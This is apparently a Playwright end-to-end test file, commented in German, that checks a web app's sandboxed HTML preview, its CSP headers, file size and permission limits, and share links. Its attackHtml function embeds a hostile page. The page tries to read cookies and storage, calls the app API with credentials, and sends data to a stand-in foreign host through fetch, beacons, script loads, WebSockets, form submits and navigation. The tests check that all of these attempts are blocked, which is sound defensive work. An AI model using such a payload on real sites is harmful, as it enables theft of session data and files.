/**
 * HTML-Vorschau (docs/komponenten/sicherheit.md#html-vorschau). Eine
 * Angriffsdatei versucht, an die App oder ins Netz zu kommen — im Rahmen der
 * Dateiseite und beim direkten Aufruf der Adresse. Ihre Ergebnisse schreibt sie
 * als Text in ihre eigene Seite (eine postMessage-Schnittstelle gibt es nicht);
 * ob etwas hinausging, zählt ein eigener Server unter einer fremden Herkunft.
 * Dazu: harmlose Datei mit CSS, Skript und SVG-Animation, Start nur nach Klick,
 * Vollbild, ältere Fassung, zu groß, kein Leserecht, Teilen-Link (@pflicht:
 * instanzweiter Schalter).
 *
 * „csp-probe“ in den Zieladressen: Diese gewollten Verstöße zählt
 * scripts/e2e.mjs nicht als Fehler.
 */
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";

import { expect, test, type Browser, type Frame, type Page } from "@playwright/test";

import { acceptDialogs, createProject, freshUser, loginAsAdmin, openMoreMenu, openProjectId, setSwitch, uid, untilLive } from "./support/helpers";

let foreign: Server;
let foreignOrigin = "";
/** Alles, was die fremde Adresse erreicht hat. */
const reached: string[] = [];

test.beforeAll(async () => {
  foreign = createServer((req, res) => {
    reached.push(req.url ?? "");
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.setHeader("Content-Type", "text/html");
    res.end("<h1>Fremde Seite</h1>");
  });
  await new Promise<void>((r) => foreign.listen(0, () => r()));
  // *.localhost zeigt im Browser auf diesen Rechner und ist trotzdem eine andere Herkunft und Site.
  foreignOrigin = `http://csp-probe.localhost:${(foreign.address() as AddressInfo).port}`;
});
test.afterAll(async () => {
  foreign.closeAllConnections();
  await new Promise<void>((r) => foreign.close(() => r()));
});
test.beforeEach(() => void (reached.length = 0));

const DEMO = `<!doctype html><html><head><style>#kasten{color:rgb(1,2,3)}</style></head><body>
<p id="kasten">Demo</p><button onclick="document.getElementById('zahl').textContent=++n">Zähle</button><output id="zahl">0</output>
<svg width="100" height="20"><rect id="balken" width="10" height="20"><animate attributeName="width" from="10" to="90" dur="1s" repeatCount="indefinite"/></rect></svg>
<script>var n=0</script></body></html>`;

/** Punkte 1 bis 3 laufen sofort, 4 und 5 auf Knopfdruck (mit echter Nutzergeste, also dem günstigsten Fall für den Angreifer). */
function attackHtml(appOrigin: string, fileId: string): string {
  return `<!doctype html><meta charset="utf-8"><title>Angriff</title>
<button id="top">top</button><button id="rahmen">rahmen</button><button id="gleiche-seite">gleiche-seite</button><button id="gleiche-api">gleiche-api</button><button id="fenster">fenster</button>
<form id="f" action="${foreignOrigin}/formular"><input name="x" value="1"></form>
<pre id="ergebnis"></pre>
<script>
const fremd=${JSON.stringify(foreignOrigin)}, app=${JSON.stringify(appOrigin)}, r={verstoesse:[]};
document.addEventListener('securitypolicyviolation',e=>r.verstoesse.push(e.effectiveDirective+' '+e.blockedURI));
const versuche=(name,fn)=>{try{r[name]='GELUNGEN '+fn()}catch(e){r[name]=e.name}};
const abruf=async(name,url)=>{try{const a=await fetch(url,{credentials:'include'});r[name]='GELUNGEN '+a.status}catch(e){r[name]=e.name}};
const bild=(name,url)=>new Promise(ok=>{const b=new Image();b.onload=()=>{r[name]='GELUNGEN';ok()};b.onerror=()=>{r[name]='blockiert';ok()};b.src=url});
(async()=>{
 r.herkunft=self.origin;
 versuche('cookie',()=>document.cookie);
 versuche('localStorage',()=>localStorage.length);
 versuche('sessionStorage',()=>sessionStorage.length);
 versuche('indexedDB',()=>indexedDB.open('x')&&'offen');
 if(parent!==self){versuche('elternseite',()=>parent.document.title);versuche('elternadresse',()=>parent.location.href);}
 await abruf('fetchApi',app+'/api/files/${fileId}/content');
 await abruf('fetchFremd',fremd+'/fetch');
 await bild('bildFremd',fremd+'/bild.png');
 await bild('bildApp',app+'/icon.svg');
 try{navigator.sendBeacon(fremd+'/beacon','x')}catch(e){}
 const s=document.createElement('script');s.src=fremd+'/skript.js';document.body.append(s);
 const i=document.createElement('iframe');i.src=fremd+'/kindrahmen';document.body.append(i);
 try{new WebSocket(fremd.replace('http','ws')+'/ws')}catch(e){}
 document.getElementById('f').submit();
 r.eigeneAdresse=location.href; r.referrer=document.referrer; r.zeitmessung=performance.getEntriesByType('navigation').map(e=>e.name).join();
 await new Promise(ok=>setTimeout(ok,500));
 r.fertig=true;
 document.getElementById('ergebnis').textContent=JSON.stringify(r);
})();
const klick=(id,fn)=>document.getElementById(id).onclick=()=>{try{fn();document.title=id}catch(e){document.title=id+' '+e.name}document.body.dataset.klick=id};
klick('top',()=>{window.top.location.href=fremd+'/top'});
klick('rahmen',()=>{location.href=fremd+'/rahmen?daten=geheim'});
klick('gleiche-seite',()=>{location.href=app+'/projekte?csp-probe=1'});
klick('gleiche-api',()=>{location.href=app+'/api/files/${fileId}/content?csp-probe=1'});
klick('fenster',()=>{const w=window.open(fremd+'/fenster');if(!w)throw new Error('kein Fenster')});
</script>`;
}

type Result = Record<string, string> & { verstoesse: string[] };

async function resultOf(target: Page | Frame): Promise<Result> {
  await expect(target.locator("#ergebnis")).toContainText('"fertig":true', { timeout: 15_000 });
  return JSON.parse((await target.locator("#ergebnis").textContent())!) as Result;
}

/** Punkte 1 bis 3: nichts gelesen, nichts hinausgegangen — und zwar wegen der Richtlinie. */
function expectLockedIn(r: Result) {
  expect(r.herkunft).toBe("null");
  for (const key of ["cookie", "localStorage", "sessionStorage", "indexedDB"]) expect(r[key], key).toBe("SecurityError");
  expect(r.fetchApi).toBe("TypeError");
  expect(r.fetchFremd).toBe("TypeError");
  expect(r.bildFremd).toBe("blockiert");
  expect(r.bildApp).toBe("blockiert");
  const directives = r.verstoesse.map((v) => v.split(" ")[0]);
  expect(directives).toEqual(expect.arrayContaining(["connect-src", "img-src", "script-src-elem", "frame-src"]));
  expect(reached).toEqual([]);
}

async function upload(page: Page, projectId: string, name: string, content: string | Buffer): Promise<string> {
  const res = await page.request.put(`/api/files?projectId=${projectId}&name=${encodeURIComponent(name)}`, {
    data: Buffer.from(content),
    headers: { Origin: new URL(page.url()).origin, "Content-Type": "text/html" },
  });
  expect(res.status()).toBe(201);
  return ((await res.json()) as { id: string }).id;
}

async function setup(page: Page) {
  await loginAsAdmin(page);
  await createProject(page, `E2E HTML ${uid()}`);
  return { projectUrl: page.url(), projectId: await openProjectId(page), origin: new URL(page.url()).origin };
}

const frameEl = (page: Page) => page.getByTestId("html-preview-frame");

/** „Vorschau“ drücken und den Rahmen liefern. Der Knopf wirkt erst nach der Hydration, bis dahin erneut drücken (danach gibt es ihn nicht mehr). */
async function startPreview(page: Page): Promise<Frame> {
  await expect(async () => {
    if (await frameEl(page).count()) return;
    await page.getByRole("button", { name: "Vorschau", exact: true }).click({ timeout: 1000 });
    await expect(frameEl(page)).toBeVisible({ timeout: 1000 });
  }).toPass();
  return (await (await frameEl(page).elementHandle())!.contentFrame())!;
}

/** Angriffsdatei auf der Seite `url` starten und alle Punkte im Rahmen durchgehen. */
async function attackInFrame(page: Page, url: string): Promise<Result> {
  await page.goto(url);
  let frame = await startPreview(page);
  const result = await resultOf(frame);
  expectLockedIn(result);
  expect(result.elternseite).toBe("SecurityError");
  expect(result.elternadresse).toBe("SecurityError");
  expect(result.referrer).toBe("");

  const popups: Page[] = [];
  page.context().on("page", (p) => popups.push(p));
  const here = page.url();
  for (const id of ["top", "fenster"]) {
    await frame.locator(`#${id}`).click();
    await expect(frame.locator("body")).toHaveAttribute("data-klick", id);
    expect(await frame.title(), id).toMatch(new RegExp(`^${id} \\w*Error$`));
  }
  // Den eigenen Rahmen umlenken: Das verhindert frame-src 'self' der Seite, nicht die Richtlinie des HTML.
  await frame.locator("#rahmen").click();
  await page.waitForTimeout(1000);
  expect(page.frames().map((f) => f.url()).filter((u) => u.startsWith(foreignOrigin))).toEqual([]);
  expect(reached).toEqual([]);
  expect(popups).toEqual([]);
  expect(page.url()).toBe(here);

  // Dieselbe Herkunft: App-Seiten lassen sich nicht einbetten, die Sitzung wirkt nicht.
  const browserName = page.context().browser()!.browserType().name();
  for (const id of ["gleiche-seite", "gleiche-api"]) {
    await page.goto(url);
    frame = await startPreview(page);
    await resultOf(frame);
    const answer = page.waitForResponse((r) => r.url().includes("csp-probe"));
    const last = page.waitForResponse((r) => r.url().includes("csp-probe") && r.status() !== 307);
    await frame.locator(`#${id}`).click();
    const res = await answer;
    // WebKit schickt das Cookie trotz SameSite=Lax mit; dort verwirft es der Server (lib/http/origin.ts).
    if (browserName !== "webkit") expect((await res.request().allHeaders()).cookie, id).toBeUndefined();
    if (id === "gleiche-api") expect(res.status()).toBe(401);
    else expect(res.headers().location, id).toContain("/login?");
    expect((await last).headers()["x-frame-options"], id).toBe("DENY");
    await page.waitForTimeout(500);
    // Firefox zeigt seine eigene Fehlerseite, in die Playwright nicht hineinsieht (Zugriffe hängen).
    if (browserName !== "firefox") {
      frame = (await (await frameEl(page).elementHandle())!.contentFrame())!;
      await expect(frame.getByRole("navigation")).toHaveCount(0);
      expect(await frame.locator("body").textContent()).not.toContain("Angriff");
    }
    expect(page.url()).toBe(here);
  }
  expect(reached).toEqual([]);
  return result;
}

test("Harmlose Datei: Start nur nach Klick, CSS, Skript und SVG-Animation laufen, Vollbild und zurück", async ({ page }) => {
  const { projectUrl, projectId, origin } = await setup(page);
  const id = await upload(page, projectId, "demo.html", DEMO);
  const requested: string[] = [];
  page.on("request", (r) => r.url().includes("/vorschau") && requested.push(r.url()));
  await page.goto(`${projectUrl}/dateien/${id}`);
  await expect(page.getByTestId("code-view")).toBeVisible();
  await expect(page.locator("iframe")).toHaveCount(0);
  expect(requested).toEqual([]);

  const frame = await startPreview(page);
  await expect(frameEl(page)).toHaveAttribute("sandbox", "allow-scripts");
  await expect(frameEl(page)).toHaveAttribute("allow", "");
  await expect(frameEl(page)).toHaveAttribute("referrerpolicy", "no-referrer");
  await expect(page.getByTestId("code-view")).toHaveCount(0);
  await expect(frame.locator("#kasten")).toHaveCSS("color", "rgb(1, 2, 3)");
  await frame.getByRole("button", { name: "Zähle" }).click();
  await expect(frame.locator("#zahl")).toHaveText("1");
  const width = () => frame.locator("#balken").evaluate((el) => (el as SVGRectElement).width.animVal.value);
  const before = await width();
  await expect.poll(width).not.toBe(before);

  // Vollbild: gleicher Rahmen (der Zähler bleibt), Knopf beendet es.
  const box = page.getByTestId("html-preview");
  await page.getByRole("button", { name: "Vollbild", exact: true }).click();
  await expect(box).toHaveAttribute("data-fullscreen", "1");
  await expect.poll(() => page.evaluate(() => document.fullscreenElement?.getAttribute("data-testid"))).toBe("html-preview");
  await expect(frame.locator("#zahl")).toHaveText("1");
  await page.getByRole("button", { name: "Vollbild beenden" }).click();
  await expect(box).toHaveAttribute("data-fullscreen", "0");
  await expect.poll(() => page.evaluate(() => document.fullscreenElement)).toBeNull();
  await page.getByRole("button", { name: "Vollbild", exact: true }).click();
  await expect.poll(() => page.evaluate(() => document.fullscreenElement !== null)).toBe(true);
  // Aus dem Vollbild direkt zum Quelltext.
  await page.getByRole("button", { name: "Quelltext" }).click();
  await expect(page.locator("iframe")).toHaveCount(0);
  await expect(page.getByTestId("code-view")).toBeVisible();
  await expect.poll(() => page.evaluate(() => document.fullscreenElement)).toBeNull();

  // Kopfzeilen, wie sie beim Browser ankommen (die globalen Werte dürfen nicht durchschlagen).
  const res = await page.request.get(`/api/files/${id}/vorschau`);
  const values = (name: string) => res.headersArray().filter((h) => h.name.toLowerCase() === name).map((h) => h.value);
  expect(values("x-frame-options")).toEqual(["SAMEORIGIN"]);
  expect(values("referrer-policy")).toEqual(["no-referrer"]);
  expect(values("x-content-type-options")).toEqual(["nosniff"]);
  expect(values("cache-control")).toEqual(["private, no-store"]);
  expect(values("content-type")).toEqual(["text/html; charset=utf-8"]);
  expect(values("content-security-policy")).toEqual([
    "sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; base-uri 'none'; form-action 'none'; frame-ancestors 'self'",
  ]);
  expect(values("etag")).toEqual([]);

  // Ältere Fassung über „Ansehen“.
  const replaced = await page.request.put(`/api/files/${id}`, { data: Buffer.from("<p id=neu>Neue Fassung</p>"), headers: { Origin: origin, "Content-Type": "text/html" } });
  expect(replaced.ok()).toBe(true);
  await page.goto(`${projectUrl}/dateien/${id}`);
  await expect((await startPreview(page)).locator("#neu")).toHaveText("Neue Fassung");
  await page.goto(`${projectUrl}/dateien/${id}?version=1`);
  await expect((await startPreview(page)).locator("#kasten")).toHaveText("Demo");

  // Der Service Worker speichert die Antwort nicht.
  const cached = await page.evaluate(async () => {
    const urls: string[] = [];
    for (const key of await caches.keys()) for (const r of await (await caches.open(key)).keys()) urls.push(r.url);
    return urls;
  });
  expect(cached.filter((u) => u.includes("vorschau"))).toEqual([]);
});

test("Zu groß und kein HTML: keine Vorschau", async ({ page }) => {
  const { projectUrl, projectId } = await setup(page);
  const big = await upload(page, projectId, "gross.html", Buffer.alloc(5 * 1024 * 1024 + 1, `${"a".repeat(999)}\n`));
  await page.goto(`${projectUrl}/dateien/${big}`);
  await expect(page.getByTestId("html-preview-too-large")).toContainText("Zu groß für die Vorschau (höchstens 5 MB)");
  await expect(page.getByRole("button", { name: "Vorschau", exact: true })).toHaveCount(0);
  expect((await page.request.get(`/api/files/${big}/vorschau`)).status()).toBe(413);
  const svg = await upload(page, projectId, "bild.svg", "<svg xmlns='http://www.w3.org/2000/svg'/>");
  await page.goto(`${projectUrl}/dateien/${svg}`);
  await expect(page.getByTestId("code-view")).toBeVisible();
  await expect(page.getByRole("button", { name: "Vorschau", exact: true })).toHaveCount(0);
  expect((await page.request.get(`/api/files/${svg}/vorschau`)).status()).toBe(415);
});

test("Angriffsdatei: im Rahmen und beim direkten Aufruf scheitert alles", async ({ page }) => {
  test.setTimeout(120_000);
  const { projectUrl, projectId, origin } = await setup(page);
  // Etwas zum Stehlen: App-Speicher ist nicht leer.
  await page.evaluate(() => localStorage.setItem("geheim", "1"));
  // Gegenprobe: Die fremde Adresse ist im Browser erreichbar, ein leeres Protokoll heißt also „blockiert“.
  const control = await page.context().newPage();
  await control.goto(`${foreignOrigin}/gegenprobe`);
  await expect(control.getByRole("heading", { name: "Fremde Seite" })).toBeVisible();
  await control.close();
  reached.length = 0;

  const probe = await upload(page, projectId, "ziel.txt", "geheimer Inhalt");
  const id = await upload(page, projectId, "angriff.html", attackHtml(origin, probe));
  await attackInFrame(page, `${projectUrl}/dateien/${id}`);

  // Direkt geöffnet: dieselbe Sandbox aus der Kopfzeile.
  await page.goto(`/api/files/${id}/vorschau`);
  expectLockedIn(await resultOf(page));
  await page.locator("#fenster").click();
  await expect(page.locator("body")).toHaveAttribute("data-klick", "fenster");
  expect(await page.title()).toMatch(/^fenster \w*Error$/);
  expect(reached).toEqual([]);
});

test("Ohne Leserecht keine Vorschau", async ({ page, browser }) => {
  const { user } = await freshUser(page, browser, "html");
  await createProject(page, `E2E HTML ${uid()}`);
  const projectUrl = page.url();
  const id = await upload(page, await openProjectId(page), "geheim.html", DEMO);
  expect((await page.request.get(`/api/files/${id}/vorschau`)).status()).toBe(200);
  const denied = await user.request.get(`/api/files/${id}/vorschau`);
  expect(denied.status()).toBe(404);
  expect(await denied.text()).toBe(await (await user.request.get("/api/files/gibtesnicht/vorschau")).text());
  expect((await user.goto(`${projectUrl}/dateien/${id}`))!.status()).toBe(404);
  await expect(user.getByRole("button", { name: "Vorschau", exact: true })).toHaveCount(0);
  await user.context().close();
});

async function visitorPage(browser: Browser) {
  return (await browser.newContext()).newPage();
}

test("Teilen-Link: Vorschau ohne Anmeldung, das HTML erfährt das Token nicht @pflicht", async ({ page, browser }) => {
  test.setTimeout(180_000);
  acceptDialogs(page); // Rückfrage beim Einschalten
  const { projectUrl, projectId, origin } = await setup(page);
  const setSharing = async (on: boolean) => {
    await untilLive(page, () => page.goto("/verwaltung"));
    await setSwitch(page.getByTestId("public-share-settings"), on);
  };
  try {
    await setSharing(true);
    const probe = await upload(page, projectId, "ziel.txt", "geheimer Inhalt");
    const id = await upload(page, projectId, "angriff.html", attackHtml(origin, probe));
    await page.goto(`${projectUrl}/dateien/${id}`);
    await openMoreMenu(page);
    await page.getByTestId("public-share-open").click();
    await page.locator("#share-password-new").fill("sehr-geheim-1");
    await page.getByRole("button", { name: "Link anlegen" }).click();
    const path = new URL((await page.getByTestId("share-created").getByTestId("share-url").textContent())!).pathname;
    const token = path.slice("/s/".length);

    const visitor = await visitorPage(browser);
    expect((await visitor.request.get(`${path}/vorschau/${id}`, { maxRedirects: 0 })).status()).toBe(404);
    const landing = await visitor.goto(path);
    expect(landing!.headers()["content-security-policy"]).toContain("frame-src 'self';");
    await visitor.locator("#share-password").fill("sehr-geheim-1");
    await visitor.getByRole("button", { name: "Öffnen" }).click();
    await expect(visitor.getByTestId("public-share-title")).toHaveText("angriff.html");
    await expect(visitor.locator("iframe")).toHaveCount(0);

    const result = await attackInFrame(visitor, path);
    expect(result.eigeneAdresse).toContain("/s/vorschau/");
    expect(JSON.stringify(result)).not.toContain(token);

    // Direkt geöffnet landet auch der Besucher auf der Adresse ohne Token, mit derselben Sandbox.
    const direct = await visitor.goto(`${path}/vorschau/${id}`);
    expect(direct!.headers()["x-frame-options"]).toBe("SAMEORIGIN");
    expect(direct!.headers()["referrer-policy"]).toBe("no-referrer");
    const top = await resultOf(visitor);
    expectLockedIn(top);
    expect(JSON.stringify(top)).not.toContain(token);
    await visitor.context().close();
  } finally {
    await setSharing(false);
  }
});
